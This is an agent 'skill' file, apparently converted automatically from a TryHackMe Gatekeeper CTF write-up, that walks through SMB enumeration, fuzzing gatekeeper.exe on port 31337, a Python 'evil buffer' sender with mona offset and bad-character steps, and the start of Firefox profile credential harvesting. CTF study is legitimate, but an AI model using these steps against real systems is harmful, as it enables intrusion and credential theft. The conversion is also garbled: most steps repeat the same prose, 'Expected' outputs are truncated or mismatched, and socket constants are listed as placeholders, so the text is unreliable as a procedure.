---
id: challenge-gatekeeper-52a836
name: Gatekeeper
description: Welcome to my another writeup! In this TryHackMe Gatekeeper room, you'll learn: Stack buffer overflow, FireFox profile credentials harvesting and more! Without further ado, let's dive in.
category: pwn
triggers: [gatekeeper, buffer_overflow, tryhackme]
tools: [nmap, netcat, python, strings, file, git, smbclient]
artifacts: [.ini]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-ed061a0c7535
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# Gatekeeper

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-ed061a0c7535.json` (`TECH-F2B3347C702F50DB`)
**Source validation:** `imported`

## When to use

- Gatekeeper
- buffer_overflow
- TryHackMe

## Steps

### 1. Background

Can you get past the gate and through the fire? Difficulty: Medium Overall difficulty for me: Easy Initial foothold: Easy Privilege escalation: Easy

**Expected:** Defeat the Gatekeeper to break the chains. But beware, fire awaits on the other side.

### 2. Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 11 ports are opened: Open Ports | Service 135,49152,49153,49154,49155,49163,49168 | Windows RPC 139,445 | SMB 3389 | RDP 31337 | Unknown

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper] └─# export RHOSTS={target_ip} ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper] └─# rustscan --ulimit 5000 -t 2000 --range=1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt [...] PORT STATE SERVICE REASON VERSION 135/tcp open msrpc syn-ack ttl 127 Microsoft Windows RPC 139/tcp open netbios-ssn syn-ack ttl 127 Microsoft Windows netbios-ssn 445/tcp open microsoft-ds syn-ack ttl 127 Windows 7 Professional 7601 Service Pack 1 microsoft-ds (workgroup: WORKGROU

### 3. SMB on Port 445

Listing all shares via smbclient: The Users share is not a default share. Users share: In the Share directory, we can see that there is a executable called gatekeeper.exe. Let's get that file! Let's take a look at that exe file! It's a 32-bit Windows executable. Looks like this executable is listening on port 31337, and we can send something to it! Documented artifact: ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper] └─# smbclient -L \\\\$RHOSTS Password for [WORKGROUP\nam]: Sharename Type Comment --------- ---- ------- ADMIN$ Disk Remote Admin C$ Disk Default share IPC$ IPC Remote IPC Users Disk

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper] └─# file gatekeeper.exe gatekeeper.exe: PE32 executable (console) Intel 80386, for MS Windows ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper] └─# strings gatekeeper.exe !This program cannot be run in DOS mode. [...] \\VBOXSVR\dostackbufferoverflowgood\dostackbufferoverflowgood\Release\dostackbufferoverflowgood.pdb [...] WSAStartup failed: %d 31337 getaddrinfo failed: %d socket() failed with error: %ld bind() failed with error: %d listen() failed with e

### 4. SMB on Port 445 (command 2)

Listing all shares via smbclient: The Users share is not a default share. Users share: In the Share directory, we can see that there is a executable called gatekeeper.exe. Let's get that file! Let's take a look at that exe file! It's a 32-bit Windows executable. Looks like this executable is listening on port 31337, and we can send something to it! Documented artifact: ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper] └─# smbclient \\\\$RHOSTS\\Users Password for [WORKGROUP\nam]: Try "help" to get a list of possible commands. smb: \> dir . DR 0 Thu May 14 21:57:08 2020 .. DR 0 Thu May 14 21:57:08 2020 Default DHR 0 Tue Jul 14 03:07:31 2009 desktop.ini AHS 174 Tue Jul 14 00:54:24 2009 Share D 0 Thu May 14 21:58:07 2020 smb: \> cd Share smb: \Share\> dir . D 0 Thu May 14 21:58:07 2020 .. D 0 Thu May 14 21:58:07 2020 gatekeeper.exe A 13312 Mon Apr 20 01:27:17 2020

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper] └─# file gatekeeper.exe gatekeeper.exe: PE32 executable (console) Intel 80386, for MS Windows ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper] └─# strings gatekeeper.exe !This program cannot be run in DOS mode. [...] \\VBOXSVR\dostackbufferoverflowgood\dostackbufferoverflowgood\Release\dostackbufferoverflowgood.pdb [...] WSAStartup failed: %d 31337 getaddrinfo failed: %d socket() failed with error: %ld bind() failed with error: %d listen() failed with e

### 5. SMB on Port 445 (command 3)

Listing all shares via smbclient: The Users share is not a default share. Users share: In the Share directory, we can see that there is a executable called gatekeeper.exe. Let's get that file! Let's take a look at that exe file! It's a 32-bit Windows executable. Looks like this executable is listening on port 31337, and we can send something to it! Documented artifact: smb: \Share\> get gatekeeper.exe

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper] └─# file gatekeeper.exe gatekeeper.exe: PE32 executable (console) Intel 80386, for MS Windows ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper] └─# strings gatekeeper.exe !This program cannot be run in DOS mode. [...] \\VBOXSVR\dostackbufferoverflowgood\dostackbufferoverflowgood\Release\dostackbufferoverflowgood.pdb [...] WSAStartup failed: %d 31337 getaddrinfo failed: %d socket() failed with error: %ld bind() failed with error: %d listen() failed with e

### 6. Gatekeeper.exe on Port 31337

Armed with the above information, let's nc into port 31337! In here, when I type something like test, it'll repeat: Hello . What if I type too many stuff that overflow the stack memory? It crashed! Now, let's transfer this execuable to our Windows virtual machine for exploiting buffer overflow locally. Documented artifact: ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper] └─# nc -nv $RHOSTS 31337 (UNKNOWN) [{target_ip}] 31337 (?) open test Hello test!!!

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper] └─# python3 -c "print('A'*100)" AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA ... AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA Hello AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA!!! AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA

### 7. Gatekeeper.exe on Port 31337 (command 2)

Armed with the above information, let's nc into port 31337! In here, when I type something like test, it'll repeat: Hello . What if I type too many stuff that overflow the stack memory? It crashed! Now, let's transfer this execuable to our Windows virtual machine for exploiting buffer overflow locally.

```bash
PS C:\Users\Student\Desktop> Invoke-WebRequest -Uri http://{target_ip}/gatekeeper.exe -Outfile gatekeeper.exe
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper] └─# python3 -c "print('A'*100)" AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA ... AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA Hello AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA!!! AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA

### 8. Initial Foothold

To exploit a buffer overflow vulnerability, we have to obtain the executable and finding various of stuff, like EIP offset, bad characters and more. To do so, I'll use a debugger called Immunity Debugger: First, run the gatekeeper.exe executable: Fire up Immunity Debugger with Administrator privilege: Attach the gatekeeper.exe process: Once attached, press F9 to Run the programme: Next, we need to connect to the debugging machine and send payload: To do this, I'll write a simple python script to

```python
#!/usr/bin/env python3

import socket

ip = '{target_ip}' # Your Windows VM IP
port = 31337 # The gatekeeper.exe listening port

payload = b'your_payload'

try:
	with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
		s.connect((ip, port))

		print('[+] Sending evil buffer...')
		s.send(payload + b'\r\n') # \r means the Enter key, \n means new line character
		print('[+] Done!')
except:
	print('[-] Unable to send/connect to the target.')
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper] └─# python3 exploit.py [+] Sending evil buffer... [+] Done! ... !mona config -set workingfolder c:\mona%p ... !mona pattern_create 1000 ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper] └─# python3 exploit.py [+] Sending evil buffer... [+] Done! ... !mona pattern_offset EIP_VALUE ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper] └─# python3 exploit.py [+] Sending evil buffer... [+] Done! ... # Generate array of all possible characters except the null byte(

### 9. Initial Foothold (command 2)

To exploit a buffer overflow vulnerability, we have to obtain the executable and finding various of stuff, like EIP offset, bad characters and more. To do so, I'll use a debugger called Immunity Debugger: First, run the gatekeeper.exe executable: Fire up Immunity Debugger with Administrator privilege: Attach the gatekeeper.exe process: Once attached, press F9 to Run the programme: Next, we need to connect to the debugging machine and send payload: To do this, I'll write a simple python script to Documented artifact: Received connection from remote host. Connection handed off to handler thread. Bytes received: 14 Bytes sent: 23 Client disconnected.

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper] └─# python3 exploit.py [+] Sending evil buffer... [+] Done! ... !mona config -set workingfolder c:\mona%p ... !mona pattern_create 1000 ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper] └─# python3 exploit.py [+] Sending evil buffer... [+] Done! ... !mona pattern_offset EIP_VALUE ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper] └─# python3 exploit.py [+] Sending evil buffer... [+] Done! ... # Generate array of all possible characters except the null byte(

### 10. Initial Foothold (command 3)

To exploit a buffer overflow vulnerability, we have to obtain the executable and finding various of stuff, like EIP offset, bad characters and more. To do so, I'll use a debugger called Immunity Debugger: First, run the gatekeeper.exe executable: Fire up Immunity Debugger with Administrator privilege: Attach the gatekeeper.exe process: Once attached, press F9 to Run the programme: Next, we need to connect to the debugging machine and send payload: To do this, I'll write a simple python script to

```python
payload = b'Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7[...]'
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper] └─# python3 exploit.py [+] Sending evil buffer... [+] Done! ... !mona config -set workingfolder c:\mona%p ... !mona pattern_create 1000 ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper] └─# python3 exploit.py [+] Sending evil buffer... [+] Done! ... !mona pattern_offset EIP_VALUE ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper] └─# python3 exploit.py [+] Sending evil buffer... [+] Done! ... # Generate array of all possible characters except the null byte(

### 11. natbat to mayor

Find the CPU architecture: It's 64-bit. Find local users: Found user: mayor and natbat He's inside the administrators group! In natbat Desktop directory, there is a Firefox.lnk shortcut file! Which means the target machine has FireFox installed! According to a FireFox official post, we can find all the profiles in %APPDATA%\Mozilla\Firefox\Profiles\! There are 2 profiles! Nothing weird in rajfzh3y.default profile. How about the ljfn812a.default-release profile? Also, according to their post, all Documented artifact: C:\Users\natbat\Desktop>net user User accounts for \\GATEKEEPER ------------------------------------------------------------------------------- Administrator Guest mayor natbat

**Expected:** C:\Users\natbat\Desktop>systeminfo Host Name: GATEKEEPER OS Name: Microsoft Windows 7 Professional OS Version: 6.1.7601 Service Pack 1 Build 7601 [...] System Type: x64-based PC ... C:\Users\natbat\Desktop>net user mayor [...] Local Group Memberships *Administrators *HomeUsers *Users [...] C:\Users\natbat\Desktop>net user natbat [...] Local Group Memberships *HomeUsers *Users [...] ... C:\Users\natbat\Desktop>dir [...] 04/21/2020 05:00 PM 1,197 Firefox.lnk [...] ... C:\Users\natbat\Desktop>dir %

### 12. natbat to mayor (command 2)

Find the CPU architecture: It's 64-bit. Find local users: Found user: mayor and natbat He's inside the administrators group! In natbat Desktop directory, there is a Firefox.lnk shortcut file! Which means the target machine has FireFox installed! According to a FireFox official post, we can find all the profiles in %APPDATA%\Mozilla\Firefox\Profiles\! There are 2 profiles! Nothing weird in rajfzh3y.default profile. How about the ljfn812a.default-release profile? Also, according to their post, all Documented artifact: C:\Users\natbat\AppData\Roaming\Mozilla\Firefox\Profiles>net share Share name Resource Remark ------------------------------------------------------------------------------- C$ C:\ Default share IPC$ Remote IPC ADMIN$ C:\Windows Remote Admin Users C:\Users

**Expected:** C:\Users\natbat\Desktop>systeminfo Host Name: GATEKEEPER OS Name: Microsoft Windows 7 Professional OS Version: 6.1.7601 Service Pack 1 Build 7601 [...] System Type: x64-based PC ... C:\Users\natbat\Desktop>net user mayor [...] Local Group Memberships *Administrators *HomeUsers *Users [...] C:\Users\natbat\Desktop>net user natbat [...] Local Group Memberships *HomeUsers *Users [...] ... C:\Users\natbat\Desktop>dir [...] 04/21/2020 05:00 PM 1,197 Firefox.lnk [...] ... C:\Users\natbat\Desktop>dir %

## Placeholders to review

`AF_INET`, `SOCK_STREAM`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
